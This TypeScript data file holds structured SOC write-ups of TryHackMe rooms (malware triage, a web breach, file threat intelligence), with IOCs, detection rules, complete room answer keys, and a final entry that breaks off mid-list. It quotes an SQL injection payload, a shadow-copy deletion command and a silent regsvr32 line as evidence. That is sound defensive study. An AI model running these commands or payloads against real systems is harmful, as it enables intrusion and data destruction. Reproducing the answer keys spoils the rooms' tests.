/*
 * The structured half of a case page: facts, attack chain, timeline,
 * indicators, response and detections — copied from each case's PDF.
 * A case without an entry still renders (summary and evidence only).
 * SERVER-ONLY: read by app/blog/[slug]/page.tsx.
 *
 * ═══ data/case-details.ts — the long-form part of each case page ═══
 * Drawn by components/blog/CaseFile.tsx. Every field is optional: fill in
 * only what the report has, and only those blocks appear.
 *
 * HOW TO ADD DETAILS FOR A CASE: add an entry to caseDetails, keyed by the
 * case id from data/cases.ts:
 *   "my-case-id": {
 *     verdict: "True positive — …",
 *     severity: "High",
 *     facts: [{ label: "Host", value: "WS-01" }],
 *     chain: [{ step: "Phishing mail opened", technique: "T1566.001" }],
 *     timeline: [{ time: "10:42", event: "Macro ran" }],
 *     iocs: [{ type: "ip", value: "1.2.3.4", note: "C2" }],   // shown defanged
 *     response: ["Isolated the host", "Blocked the domain"],
 *     detection: [{ title: "YARA rule", lang: "yara", code: "rule x { … }" }],
 *     outcome: { detectedIn: "4 min", containedIn: "22 min", prevented: "…" },
 *   },
 * The figures at the top of the case ("By the numbers") are counted from
 * these fields automatically — lib/case-numbers.ts.
 * The allowed fields are the CaseDetail type right below.
 */

export type IocType = "ip" | "domain" | "url" | "email" | "hash" | "file" | "registry" | "account" | "other";

export type CaseDetail = {
  /** One-line outcome: what the alert really was */
  verdict?: string;
  severity?: "Critical" | "High" | "Medium" | "Low";
  /** Key/value facts for the side box */
  facts?: readonly { label: string; value: string }[];
  /** The attack as a chain of steps, each optionally tagged with an ATT&CK id */
  chain?: readonly { step: string; technique?: string }[];
  timeline?: readonly { time: string; event: string }[];
  iocs?: readonly { type: IocType; value: string; note?: string }[];
  /** What was done (or recommended) to contain and fix it */
  response?: readonly string[];
  /** Detection content written in the report (YARA, Wazuh, Sigma, SPL …) */
  detection?: readonly { title: string; lang: string; code: string }[];
  /** Number of pages in the PDF — the read time is derived from it */
  pages?: number;
  /** Shown as a banner when the work was done as a team */
  team?: string;
  /** Extra documents that belong to the case */
  attachments?: readonly { label: string; href: string }[];
  /** "What I'd do differently" — written by the author */
  lessons?: string;
  /** A room / lab's own questions with the answers found, in order. `task`
   *  groups them under the room's task name (shown once per group). */
  answers?: readonly { task?: string; q: string; a: string }[];
  /** MEASURED results, shown first in the "By the numbers" strip. Fill these
   *  in only for a case where they were really measured — never an estimate:
   *    detectedIn:  "4 min"    alert → confirmed
   *    containedIn: "22 min"   confirmed → host isolated / account disabled
   *    prevented:   one sentence on what did not happen because of it */
  outcome?: { detectedIn?: string; containedIn?: string; prevented?: string };
};

/* Re-used text, so many entries can share it */
const LD = "LetsDefend SOC simulator";

export const caseDetails: Record<string, CaseDetail> = {
  "mal-malware-introductory": {
    verdict: "Static triage of the room's samples, no sample was run: aws.exe, NetLogo.exe and vlc.exe have no antivirus detections on VirusTotal (NetLogo.exe is still described as a DLL side-loading loader), the Task 10 file is packed with FSG 1.0, the Task 12 DLL (original name Lab03-02.dll) imports service, registry and network APIs and contains 'practicalmalwareanalysis.com', and ComplexCalculator.exe is flagged by 1 of 70 engines",
    severity: "Medium",
    facts: [
      { label: "Platform", value: "TryHackMe · MAL: Malware Introductory (Malware Analysis series) — 14 tasks, 176 points, 45 min room" },
      { label: "Environment", value: "Windows analysis VM 10.130.176.188 over RDP from a Kali VM (VMware) — samples in Desktop\\Tasks\\Task 7 … Task 14" },
      { label: "Method", value: "Static analysis only — the screenshots show no sample being executed" },
      { label: "Hashing", value: "PowerShell: Get-FileHash -Algorithm md5 <file> · HashTab (File Hashes tab)" },
      { label: "Reputation", value: "VirusTotal, looked up from my own browser outside the VM" },
      { label: "Packers / headers", value: "PEiD v0.95 · PE Explorer · pestudio 9.09" },
      { label: "Strings / disassembly", value: "Sysinternals strings64.exe · IDA Freeware (Imports tab)" },
      { label: "aws.exe", value: "MD5 D2778164EF643BA8F44CC202EC7EF157 · 73 KB · VirusTotal 0/69 (Code insights: Suspicious, Python-script launcher)" },
      { label: "NetLogo.exe", value: "MD5 59CB421172A89E1E16C11A428326952C · 49 KB · VirusTotal 0/48 (Code insights: DLL side-loading loader for packager.dll)" },
      { label: "vlc.exe", value: "MD5 5416BE1B8B04B1681CB39CF0E2CAAD9F · 962.70 KB · VirusTotal 0/70" },
      { label: "Task 10 file 6F431F46547DB2628", value: "4.64 KB · PEiD: FSG 1.0 -> dulek/xt (packed)" },
      { label: "Task 12 file 67844C01", value: "24,065 bytes · 32-bit i386 DLL · 5 imported DLLs · 85 imports · 37 pestudio indicators · original name Lab03-02.dll" },
      { label: "install.exe (Task 13)", value: "IDA Freeware — 9 references to the 'msi' library in the Imports tab" },
      { label: "ComplexCalculator.exe", value: "MD5 f5bd8e6dc6782ed4dfa62b8215bdc429 · 59 KB · VirusTotal 1/70 (Trapmine) · PEiD: Nothing found" },
      { label: "Clock", value: "Times below are the host clock; the analysis VM clock ran two hours behind (10:19 VM = 12:19 host)" },
    ],
    chain: [
      { step: "Theory: a malware attack has two essential steps — Delivery, then Execution — and leaves host-based and network-based signatures (for WannaCry, many Samba connection attempts from EternalBlue)" },
      { step: "Connected to the Windows analysis VM over RDP and opened the Tasks folder (Task 7 to Task 14 hold the samples)" },
      { step: "Task 7: MD5 of aws.exe and NetLogo.exe with PowerShell Get-FileHash, MD5 of vlc.exe from the HashTab File Hashes tab" },
      { step: "Task 8: looked the three files up on VirusTotal outside the VM — vlc.exe 0/70, NetLogo.exe 0/48, the 73 KB aws.exe file 0/69 — answers Nay, Nay, Nay" },
      { step: "NetLogo.exe: VirusTotal Code insights describe a loader for a DLL side-loading attack — it loads packager.dll and calls start_launcher / stop_launcher, and shows 'packager.dll not found' if the DLL is missing", technique: "T1574.001" },
      { step: "aws.exe: Code insights call it a Python-script launcher (Suspicious) while the file is tagged trusted, known-distributor and legit — one more case where the detection count alone is not the answer" },
      { step: "Task 9: PEiD v0.95 on the DLL and the .bin file — Microsoft Visual C++ 6.0 DLL and Microsoft Visual C++ 6.0, PEiD names a compiler here and reports no packer" },
      { step: "Task 10: PEiD on 6F431F46547DB2628 reports FSG 1.0 -> dulek/xt — the file is packed, which hides its code from static analysis", technique: "T1027.002" },
      { step: "Task 11 (reading only): the room contrasts the IDA Imports tab of a normal program with an obfuscated one — obfuscation leaves very little to read" },
      { step: "Task 12: PE Explorer on 67844C01 — i386, 4 sections, timestamp 0x4CA13E29, GUI subsystem, Import Viewer lists KERNEL32, ADVAPI32, WS2_32, WININET and MSVCRT (CreateProcessA among the KERNEL32 imports) — 5 unique imports" },
      { step: "PEiD says Microsoft Visual C++ 6.0 DLL [Overlay]; pestudio shows entropy 6.344, 5 exports, an unknown overlay, an invalid checksum (0x0) and none of CFG, DEP, ASLR, GS or Code Integrity" },
      { step: "pestudio indicators: 37, with 17 blacklisted strings, ws2_32.dll and wininet.dll blacklisted, 29 of 85 imports blacklisted (CreateService, DeleteService, RegCreateKeyA, WSASocketA, connect, send, recv, InternetOpenA, HttpSendRequestA, InternetReadFile …); original file name Lab03-02.dll" },
      { step: "Strings: practicalmalwareanalysis.com (the room's answer), serve.html, cmd.exe /c, SYSTEM\\CurrentControlSet\\Services\\, SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Svchost, svchost.exe -k netsvcs, IPRIP, 'Intranet Network Awareness (INA+)' and base64 strings that decode to connect, sleep and quit" },
      { step: "Task 13: opened install.exe in IDA Freeware, waited for the auto-analysis, typed 'msi' in the Imports filter — 9 imports (MsiEvaluateConditionW, MsiCloseHandle, MsiRecordReadStream, MsiViewFetch, MsiViewExecute, MsiOpenDatabaseW, MsiRecordGetStringW, MsiDatabaseOpenView, MsiGetFileVersionW)" },
      { step: "Task 14: ComplexCalculator.exe — MD5 f5bd8e6dc6782ed4dfa62b8215bdc429, VirusTotal 1/70 (Trapmine Suspicious.low.ml.score), strings64.exe last string 'd:h:', PEiD 'Nothing found' — all four answers accepted" },
    ],
    timeline: [
      { time: "3 Dec 2026 · 12:18", event: "Room opened at 33% — Tasks 1 to 5 (theory) done, Task 6 VM deployed (10.130.176.188)" },
      { time: "12:18 – 12:19", event: "Task 2 and Task 3 reviewed — answers Stuxnet, Wannacry, Delivery, Execution, Host-Based Signatures, Network-Based Signatures" },
      { time: "12:19", event: "Static vs dynamic analysis and the provided tools (PE Tools, IDA Freeware, WinDbg, Sysinternals) read; RDP desktop opened" },
      { time: "12:20", event: "Tasks folder opened — Task 7 files aws.exe, NetLogo.exe, vlc.exe; HashTab on vlc.exe" },
      { time: "12:21 – 12:22", event: "Get-FileHash MD5 of aws.exe and NetLogo.exe in PowerShell" },
      { time: "12:22", event: "VirusTotal lookups of the three files — 0/69, 0/48, 0/70" },
      { time: "12:24 – 12:25", event: "Task 9: PEiD on the DLL and the .bin file" },
      { time: "12:26", event: "Task 10: PEiD on 6F431F46547DB2628 — FSG 1.0 -> dulek/xt" },
      { time: "12:28 – 12:29", event: "Task 12: PE Explorer headers and Import Viewer of 67844C01; PEiD [Overlay]" },
      { time: "12:30 – 12:31", event: "pestudio 9.09 — hashes, indicators, libraries, imports and strings (practicalmalwareanalysis.com)" },
      { time: "12:32 – 12:33", event: "Task 13: install.exe in IDA Freeware, Imports tab filtered with 'msi'" },
      { time: "12:34", event: "Task 14: Get-FileHash MD5 of ComplexCalculator.exe, VirusTotal 1/70" },
      { time: "12:36 – 12:37", event: "strings64.exe on ComplexCalculator.exe (last string d:h:) and PEiD — Nothing found" },
      { time: "After 12:37", event: "Last answers accepted — room completed: 14 tasks, 176 points" },
    ],
    iocs: [
      { type: "hash", value: "d2778164ef643ba8f44cc202ec7ef157", note: "aws.exe — MD5 (no detections on VirusTotal)" },
      { type: "hash", value: "28b001bb9a72ae7a24242bfab248d767a1ac5dec981c672a3944f7a072375e9a", note: "VirusTotal SHA256 page of the 73 KB file looked up for aws.exe (0/69)" },
      { type: "hash", value: "59cb421172a89e1e16c11a428326952c", note: "NetLogo.exe — MD5 (0/48 on VirusTotal)" },
      { type: "hash", value: "e86ee0e2f0aec066c3315b40f754ee25ac3c7d3db7dec20c2e82c8d9f5695536", note: "NetLogo.exe — SHA256 (VirusTotal Code insights: DLL side-loading loader)" },
      { type: "hash", value: "5416be1b8b04b1681cb39cf0e2caad9f", note: "vlc.exe — MD5 (0/70 on VirusTotal)" },
      { type: "hash", value: "900021691973aafe47b125d51e1bae5192760e91552dda0c7051226640c0a248", note: "vlc.exe — SHA256 (0/70 on VirusTotal)" },
      { type: "hash", value: "84882c9d43e23d63b82004fae74ebb61", note: "67844C01 (Lab03-02.dll) — MD5, from pestudio" },
      { type: "hash", value: "c6fb3b50d946bec6f391aefa4e54478cf8607211", note: "67844C01 (Lab03-02.dll) — SHA1, from pestudio" },
      { type: "hash", value: "5eced7367ed63354b4ed5c556e2363514293f614c2c2eb187273381b2ef5f0f9", note: "67844C01 (Lab03-02.dll) — SHA256, from pestudio" },
      { type: "hash", value: "f5bd8e6dc6782ed4dfa62b8215bdc429", note: "ComplexCalculator.exe — MD5" },
      { type: "hash", value: "0cab8c9814b28b2bd15bc446bed045c43498c4b4c54eac62f534c29fc7f7eaab", note: "ComplexCalculator.exe — SHA256 (1/70 on VirusTotal, Trapmine)" },
      { type: "domain", value: "practicalmalwareanalysis.com", note: "String inside 67844C01 — the URL the room asks for" },
      { type: "file", value: "serve.html", note: "String inside 67844C01" },
      { type: "file", value: "packager.dll", note: "DLL that NetLogo.exe tries to load (VirusTotal Code insights)" },
      { type: "file", value: "Lab03-02.dll", note: "Original file name of 67844C01 (pestudio)" },
      { type: "registry", value: "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Svchost", note: "Registry path string inside 67844C01" },
      { type: "registry", value: "SYSTEM\\CurrentControlSet\\Services\\", note: "Registry path string inside 67844C01" },
      { type: "other", value: "%SystemRoot%\\System32\\svchost.exe -k netsvcs", note: "Command-line string inside 67844C01" },
      { type: "other", value: "Intranet Network Awareness (INA+)", note: "String inside 67844C01, next to the string IPRIP" },
      { type: "other", value: "FSG 1.0 -> dulek/xt", note: "Packer PEiD reports for 6F431F46547DB2628" },
    ],
    response: [
      "Hash every unknown file (MD5 and SHA-256) and look the hash up before opening the file — Get-FileHash is built into PowerShell",
      "Do not trust a clean detection count: NetLogo.exe is 0/48 on VirusTotal but its Code insights describe a DLL side-loading loader — read the details and the community tab too",
      "Run PEiD (or a similar tool) first: a packer such as FSG 1.0 means the imports and strings are hidden and static results will be thin",
      "Check imports and strings for IOCs — domains, service names, registry paths and command lines such as svchost.exe -k netsvcs",
      "Treat APIs such as CreateService, RegCreateKeyA, WSASocketA and InternetOpenA together as a warning sign: a possible service that installs itself and talks to the network",
      "In a real case, search the endpoints for the file hashes and block the domain found in the strings",
      "Keep dynamic analysis for an isolated environment — running ransomware loses the files, running a worm infects the LAN",
    ],
    detection: [
      {
        title: "YARA — strings seen in 67844C01 (Lab03-02.dll)",
        lang: "yara",
        code: `rule MAL_Lab03_02_Service_DLL_Strings
{
    meta:
        description = "Strings seen in 67844C01 (original name Lab03-02.dll) - TryHackMe MAL: Malware Introductory"
        sample_sha256 = "5eced7367ed63354b4ed5c556e2363514293f614c2c2eb187273381b2ef5f0f9"
    strings:
        $domain  = "practicalmalwareanalysis.com" ascii
        $page    = "serve.html" ascii
        $display = "Intranet Network Awareness (INA+)" ascii
        $svchost = "%SystemRoot%\\\\System32\\\\svchost.exe -k netsvcs" ascii
        $regkey  = "SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Svchost" ascii
        $svcname = "IPRIP" ascii
        $msg     = "uninstall is starting" ascii
    condition:
        uint16(0) == 0x5A4D and filesize < 200KB and 5 of them
}`,
      },
    ],
    answers: [
      { task: "Task 2 · Understanding Malware Campaigns", q: "What is the famous example of a targeted attack-esque Malware that targeted Iran?", a: "Stuxnet" },
      { task: "Task 2 · Understanding Malware Campaigns", q: "What is the name of the Ransomware that used the Eternalblue exploit in a \"Mass Campaign\" attack?", a: "Wannacry" },
      { task: "Task 3 · Identifying if a Malware Attack has Happened", q: "Name the first essential step of a Malware Attack?", a: "Delivery" },
      { task: "Task 3 · Identifying if a Malware Attack has Happened", q: "Now name the second essential step of a Malware Attack?", a: "Execution" },
      { task: "Task 3 · Identifying if a Malware Attack has Happened", q: "What type of signature is used to classify remnants of infection on a host?", a: "Host-Based Signatures" },
      { task: "Task 3 · Identifying if a Malware Attack has Happened", q: "What is the name of the other classification of signature used after a Malware attack?", a: "Network-Based Signatures" },
      { task: "Task 7 · Obtaining MD5 Checksums of Provided Files", q: "The MD5 Checksum of aws.exe", a: "D2778164EF643BA8F44CC202EC7EF157" },
      { task: "Task 7 · Obtaining MD5 Checksums of Provided Files", q: "The MD5 Checksum of Netlogo.exe", a: "59CB421172A89E1E16C11A428326952C" },
      { task: "Task 7 · Obtaining MD5 Checksums of Provided Files", q: "The MD5 Checksum of vlc.exe", a: "5416BE1B8B04B1681CB39CF0E2CAAD9F" },
      { task: "Task 8 · Now lets see if the MD5 Checksums have been analysed before", q: "Does Virustotal report this MD5 Checksum / file aws.exe as malicious? (Yay/Nay)", a: "Nay" },
      { task: "Task 8 · Now lets see if the MD5 Checksums have been analysed before", q: "Does Virustotal report this MD5 Checksum / file Netlogo.exe as malicious? (Yay/Nay)", a: "Nay" },
      { task: "Task 8 · Now lets see if the MD5 Checksums have been analysed before", q: "Does Virustotal report this MD5 Checksum / file vlc.exe as malicious? (Yay/Nay)", a: "Nay" },
      { task: "Task 9 · Identifying if the Executables are obfuscated / packed", q: "What does PeID propose 1DE9176AD682FF.dll being packed with?", a: "Microsoft Visual C++ 6.0 DLL" },
      { task: "Task 9 · Identifying if the Executables are obfuscated / packed", q: "What does PeID propose AD29AA1B.bin being packed with?", a: "Microsoft Visual C++ 6.0" },
      { task: "Task 10 · What is Obfuscation / Packing?", q: "What packer does PeID report file \"6F431F46547DB2628\" to be packed with?", a: "FSG 1.0 -> dulek/xt" },
      { task: "Task 12 · Introduction to Strings", q: "What is the URL that is outputted after using \"strings\"", a: "practicalmalwareanalysis.com" },
      { task: "Task 12 · Introduction to Strings", q: "How many unique \"Imports\" are there?", a: "5" },
      { task: "Task 13 · Introduction to Imports", q: "How many references are there to the library \"msi\" in the \"Imports\" tab of IDA Freeware for \"install.exe\"", a: "9" },
      { task: "Task 14 · Practical Summary", q: "What is the MD5 Checksum of the file?", a: "f5bd8e6dc6782ed4dfa62b8215bdc429" },
      { task: "Task 14 · Practical Summary", q: "Does Virustotal report this file as malicious? (Yay/Nay)", a: "Yay" },
      { task: "Task 14 · Practical Summary", q: "What is the last string outputted?", a: "d:h:" },
      { task: "Task 14 · Practical Summary", q: "What is the output of PeID when trying to detect what packer is used by the file?", a: "Nothing Found" },
    ],
  },
  "detecting-web-attacks": {
    verdict: "Breach confirmed from one address, 192.168.1.10: ffuf fuzzed the site and found /login.php, Hydra brute-forced the admin account (password astrongpassword123, answered 302 → /account), then sqlmap's always-true injection on /account/changeusername.php dumped the users table — alice, bob, admin and the flag THM{dumped_the_db}",
    severity: "Critical",
    facts: [
      { label: "Platform", value: "TryHackMe · SOC Level 1 (Web Security Monitoring) — 7 tasks, 88 points" },
      { label: "Scenario", value: "TryBankMe, a small online bank: customer data leaked on a darknet forum — retrace the attack" },
      { label: "Evidence", value: "access.log (Apache access log) · traffic.pcap (446 packets) on the analyst's Ubuntu desktop" },
      { label: "Attacker", value: "192.168.1.10 (VMware NIC 00:0c:29:df:fc:9a) — 253 packets, 38 HTTP requests" },
      { label: "Target", value: "192.168.1.9:80 — Apache/2.4.52 (Ubuntu), PHP login and account pages" },
      { label: "Attack date", value: "20 Aug 2025, 07:37:38 – 07:38:21 UTC — 43 seconds from first fuzz to database dump" },
      { label: "Tools seen", value: "FFUF v2.1.0 · Mozilla/5.0 (Hydra) · sqlmap/stable — each named itself in its User-Agent" },
      { label: "My tools", value: "Pluma (log) · CyberChef URL Decode · Wireshark: http && ip.src==192.168.1.10, Follow HTTP Stream" },
      { label: "Compromised", value: "Account admin (brute-forced password) · the users table (ids, usernames, e-mails, flag row)" },
      { label: "Investigated", value: "24 Nov 2026, 19:04 – 19:24 (Cairo)" },
    ],
    chain: [
      { step: "07:37:38 — ffuf (User-Agent FFUF v2.1.0) requests 13 paths in two seconds: /social, /images, /manage, /corporate, /company, /files, /features, /jobs, /adminpanel answer 404; /login.php, /home, /catalog and /products answer 200", technique: "T1595.003" },
      { step: "07:38:09 — Hydra (User-Agent Mozilla/5.0 (Hydra), HTTP/1.0) loads /login.php 11 times, then posts 11 login attempts in the same second (every one I opened was for the user admin)", technique: "T1110.001" },
      { step: "Each failed guess gets 200 with 457 bytes and 'Invalid username or password' (password123, summertime2002 …); the guess astrongpassword123 (TCP stream 32) gets 302 Found, Location: /account" },
      { step: "Right after, the tool follows the redirect: GET /account (301) → GET /account/ (200) — logged in as admin with a valid password", technique: "T1078" },
      { step: "07:38:20 — sqlmap (User-Agent sqlmap/stable, with a PHP session cookie) sends GET /account/changeusername.php?q=%25%27+OR+%271%27%3D%271 — URL-decoded: %' OR '1'='1", technique: "T1190" },
      { step: "The page builds its query by string concatenation and even prints it (DEBUG): SELECT id, username, email FROM users WHERE username LIKE '%%' OR '1'='1%'" },
      { step: "The always-true condition returns every row of users: 1 alice alice@example.com · 2 bob bob@example.com · 3 admin admin@example.com · 4 flag THM{dumped_the_db} — the data that leaked", technique: "T1213.006" },
    ],
    timeline: [
      { time: "20 Aug 2025 · 07:37:38 UTC", event: "Directory fuzz starts — FFUF v2.1.0, first request GET /login.php (200)" },
      { time: "07:37:40", event: "Last fuzz request: GET /adminpanel (404) — 13 paths tried" },
      { time: "07:38:09", event: "Hydra: 11 GET /login.php, then 11 POST /login.php (login attempts)" },
      { time: "07:38:09", event: "POST with astrongpassword123 → 302 Found, Location: /account" },
      { time: "07:38:09 – 07:38:10", event: "GET /account (301) → GET /account/ (200): logged in" },
      { time: "07:38:20 – 07:38:21", event: "sqlmap: GET /account/changeusername.php with the injection → 200, the users table in the page" },
      { time: "24 Nov 2026 · 19:09 (Cairo)", event: "My investigation: access.log read — the three User-Agents, the 302, the sqlmap URL" },
      { time: "19:11", event: "Payload URL-decoded in CyberChef" },
      { time: "19:13 – 19:20", event: "traffic.pcap in Wireshark: POST bodies, the 302 for astrongpassword123, the dumped table in stream 44" },
      { time: "19:23", event: "WAF task — block rule for User-Agent BotTHM; room completed, 7 tasks, 88 points" },
    ],
    iocs: [
      { type: "ip", value: "192.168.1.10", note: "Attacker — fuzzing, brute force and SQL injection" },
      { type: "ip", value: "192.168.1.9", note: "Victim web server (Apache/2.4.52, port 80)" },
      { type: "other", value: "FFUF v2.1.0", note: "User-Agent of the directory fuzz" },
      { type: "other", value: "Mozilla/5.0 (Hydra)", note: "User-Agent of the brute force (HTTP/1.0)" },
      { type: "other", value: "sqlmap/stable", note: "User-Agent of the SQL injection" },
      { type: "url", value: "http://192.168.1.9/login.php", note: "Brute-forced login form (username / password fields)" },
      { type: "url", value: "http://192.168.1.9/account/changeusername.php?q=%25%27+OR+%271%27%3D%271", note: "Injected request — decoded: %' OR '1'='1" },
      { type: "account", value: "admin", note: "Compromised — password astrongpassword123 found by Hydra" },
      { type: "other", value: "SELECT id, username, email FROM users WHERE username LIKE '%%' OR '1'='1%'", note: "Query printed by the page's DEBUG output" },
      { type: "other", value: "THM{dumped_the_db}", note: "Flag row read from the users table" },
    ],
    response: [
      "Reset the admin password and every session of the account; check what was done with it after 07:38:09",
      "Tell the users in the leaked table (alice, bob, admin) and treat their e-mail addresses as exposed",
      "Fix changeusername.php: parameterised queries instead of string concatenation, and remove the DEBUG output that printed the SQL",
      "Rate-limit and lock /login.php after a few failures, add MFA for admin accounts, and ban passwords like astrongpassword123",
      "Block 192.168.1.10 and alert on attack-tool User-Agents (ffuf, Hydra, sqlmap) — they are easy to fake, so never rely on them alone",
      "Put a WAF in front of the site with the OWASP managed rules (SQL injection, scanners) and a rate rule on the login page",
      "Log POST bodies of the login form somewhere safe (or at least the result of each attempt): the access log alone could not show the guesses",
    ],
    detection: [
      {
        title: "Splunk — brute force that ends in a redirect (many POSTs, then a 302)",
        lang: "spl",
        code: `index=web sourcetype=access_combined uri_path="/login.php" method=POST
| bin _time span=1m
| stats count AS attempts, count(eval(status=302)) AS successes, values(useragent) AS agents BY _time, clientip
| where attempts >= 10 AND successes >= 1
| sort - attempts`,
      },
      {
        title: "Sigma — SQL injection patterns in the URL",
        lang: "yaml",
        code: `title: SQL Injection Pattern in Web Request
status: experimental
description: Always-true conditions and UNION/SLEEP probes in the URI, raw or URL-encoded (T1190)
logsource:
  category: webserver
detection:
  selection:
    cs-uri-query|contains:
      - "' OR '1'='1"
      - '%27+OR+%271%27%3D%271'
      - '%27%20OR%20%271%27%3D%271'
      - 'UNION SELECT'
      - 'UNION+SELECT'
      - 'SLEEP('
  condition: selection
level: high
tags:
  - attack.initial-access
  - attack.t1190`,
      },
      {
        title: "Sigma — attack tools announcing themselves in the User-Agent",
        lang: "yaml",
        code: `title: Web Attack Tool User-Agent
status: experimental
description: ffuf, Hydra and sqlmap as seen in this breach (easy to change — pair with rate rules)
logsource:
  category: webserver
detection:
  selection:
    cs-user-agent|contains:
      - 'FFUF'
      - '(Hydra)'
      - 'sqlmap'
      - 'Nikto'
      - 'gobuster'
  condition: selection
level: medium
tags:
  - attack.reconnaissance
  - attack.t1595.003
  - attack.credential-access
  - attack.t1110.001`,
      },
    ],
    answers: [
      { task: "Task 2 · Client-Side Attacks", q: "What class of attacks relies on exploiting the user's behavior or device?", a: "Client-Side" },
      { task: "Task 2 · Client-Side Attacks", q: "What is the most common client-side attack?", a: "XSS" },
      { task: "Task 3 · Server-Side Attacks", q: "What class of attacks relies on exploiting vulnerabilities within web servers?", a: "Server-Side" },
      { task: "Task 3 · Server-Side Attacks", q: "Which server-side attack lets attackers abuse forms to dump database contents?", a: "SQLi" },
      { task: "Task 4 · Log-Based Detection", q: "What is the attacker's User-Agent while performing the directory fuzz?", a: "FFUF v2.1.0" },
      { task: "Task 4 · Log-Based Detection", q: "What is the name of the page on which the attacker performs a brute-force attack?", a: "/login.php" },
      { task: "Task 4 · Log-Based Detection", q: "What is the complete, decoded SQLi payload the attacker uses on the /changeusername.php form?", a: "%' OR '1'='1" },
      { task: "Task 5 · Network-Based Detection", q: "What password does the attacker successfully identify in the brute-force attack?", a: "astrongpassword123" },
      { task: "Task 5 · Network-Based Detection", q: "What is the flag the attacker found in the database using SQLi?", a: "THM{dumped_the_db}" },
      { task: "Task 6 · Web Application Firewall", q: "What do WAFs inspect and filter?", a: "Web Requests" },
      { task: "Task 6 · Web Application Firewall", q: "Create a custom firewall rule to block any User-Agent that matches \"BotTHM\".", a: "If User-Agent contains \"BotTHM\" then block" },
    ],
  },
  "file-and-hash-threat-intel": {
    verdict: "All four files in 'CTI Files' are malicious: bl0gger.exe (BlackMoon trojan that runs a silent regsvr32), Morse-Code-Analyzer.exe (IcedID / Slepak loader using DLL side-loading), payroll.pdf.exe (Gh0st RAT hiding behind a double extension and the name svchost.dll) and Challenge.bin.sample (Akira ransomware that deletes every shadow copy)",
    severity: "Critical",
    facts: [
      { label: "Platform", value: "TryHackMe · SOC Level 1 (Threat Analysis Tools) — 6 tasks, 144 points" },
      { label: "Workstation", value: "Windows analyst VM, user matthew.collins — folder Desktop\\CTI Files (4 files)" },
      { label: "Method", value: "Enrich by name, path and hash only — nothing was executed" },
      { label: "Hashing", value: "PowerShell: Get-FileHash -Algorithm sha256 <file>" },
      { label: "Lookups", value: "VirusTotal · MalwareBazaar · Hybrid Analysis · TryDetectThis 2.0 (trydetectthis.thm:8080)" },
      { label: "bl0gger.exe", value: "51/61 VirusTotal · Hybrid Analysis 100/100 · BlackMoon / VirTool / FlyStudio" },
      { label: "Morse-Code-Analyzer.exe", value: "60/71 VirusTotal (Slepak) · MalwareBazaar signature IcedID · CyberFortress: clean" },
      { label: "payroll.pdf.exe", value: "63/71 VirusTotal · Gh0st RAT (Farfli / Redosdru) · real name server.exe / svchost.dll" },
      { label: "Challenge.bin.sample", value: "60/70 VirusTotal · 61 malicious on TryDetectThis · Akira ransomware (PUNK SPIDER)" },
    ],
    chain: [
      { step: "Turned on 'File name extensions' in Explorer: payroll.pdf is really payroll.pdf.exe — an executable dressed as a PDF", technique: "T1036.007" },
      { step: "Hashed all four files with Get-FileHash (SHA256) and looked each one up instead of opening it" },
      { step: "bl0gger.exe on VirusTotal: 51/61 engines, BlackMoon / VirTool labels, built with Visual C++ 6.0, first submitted 2025-05-15 12:03:49 UTC" },
      { step: "bl0gger.exe in the Hybrid Analysis sandbox: it registers a fake ActiveX control silently — regsvr32 %WINDIR%\\Media\\ActiveX.ocx /s — a signed Windows binary used to run its code", technique: "T1218.010" },
      { step: "The same process tree shows werfault.exe started twice (the Windows error reporter) with its own mutexes" },
      { step: "Morse-Code-Analyzer.exe: a packed loader / crypter (VirusTotal 'trojan.slepak', MalwareBazaar 'IcedID'); only CyberFortress called it clean, so one 'clean' verdict is not enough" },
      { step: "Morse-Code-Analyzer.exe is flagged for persistence and privilege escalation through DLL side-loading", technique: "T1574.001" },
      { step: "payroll.pdf.exe: a Gh0st RAT variant whose real names are server.exe and svchost.dll — a system file name to look harmless", technique: "T1036" },
      { step: "payroll.pdf.exe is linked to the download URL hxxp://121.182.174.27:3000/server.exe; the sandbox pulled 454 strings out of it" },
      { step: "Challenge.bin.sample: MalwareBazaar signature Akira, VirusTotal 'ransomware.akira/dump', Hybrid Analysis Ransom.Akira.Generic (PUNK SPIDER)" },
      { step: "TryDetectThis: Akira deletes every Volume Shadow Copy with PowerShell and WMI so the victim cannot restore files", technique: "T1490" },
      { step: "The deletion runs through PowerShell (Get-WmiObject Win32_Shadowcopy | Remove-WmiObject)", technique: "T1059.001" },
      { step: "…using Windows Management Instrumentation", technique: "T1047" },
      { step: "It walks folders and processes to find what to encrypt", technique: "T1083" },
      { step: "Files are encrypted and akira_readme.txt — payment instructions and Tor links — is dropped in every encrypted folder", technique: "T1486" },
    ],
    timeline: [
      { time: "23 Nov 2026 · 17:51", event: "VM started — CTI Files folder with four files, TryDetectThis on the desktop" },
      { time: "17:52", event: "Extensions shown in Explorer — payroll.pdf.exe found (double extension)" },
      { time: "17:54", event: "SHA256 of bl0gger.exe taken with Get-FileHash" },
      { time: "17:56 – 17:57", event: "bl0gger.exe on VirusTotal: 51/61, details and first submission date" },
      { time: "17:58", event: "Morse-Code-Analyzer.exe hashed — 60/71 on VirusTotal" },
      { time: "17:59", event: "MalwareBazaar: IcedID signature, CyberFortress the one 'clean' vendor" },
      { time: "18:08 – 18:14", event: "Hybrid Analysis on bl0gger.exe: tags, process tree, regsvr32 command line, werfault.exe mutexes" },
      { time: "18:14 – 18:16", event: "payroll.pdf.exe hashed — Hybrid Analysis 100/100, VirusTotal 63/71 Gh0st RAT (svchost.dll)" },
      { time: "18:23 – 18:25", event: "Challenge.bin.sample hashed — MalwareBazaar, VirusTotal and Hybrid Analysis all say Akira" },
      { time: "18:29 – 18:32", event: "TryDetectThis 2.0 report: YARA hits, dropped file, shadow-copy command, technique mapping" },
      { time: "18:32", event: "Last answer (T1490) — room completed, 6 tasks, 144 points" },
    ],
    iocs: [
      { type: "hash", value: "2672b6688d7b32a90f9153d2ff607d6801e6cbde61f509ed36d0450745998d58", note: "bl0gger.exe — SHA256 (BlackMoon)" },
      { type: "hash", value: "de30aa2610c11376251cba21a9323c83", note: "bl0gger.exe — MD5" },
      { type: "hash", value: "eff8ed1e41e81933909f201ccb1ca7461841684e", note: "bl0gger.exe — SHA1" },
      { type: "hash", value: "0a16a06cf586b598d76b4843b67cf2de", note: "bl0gger.exe — imphash" },
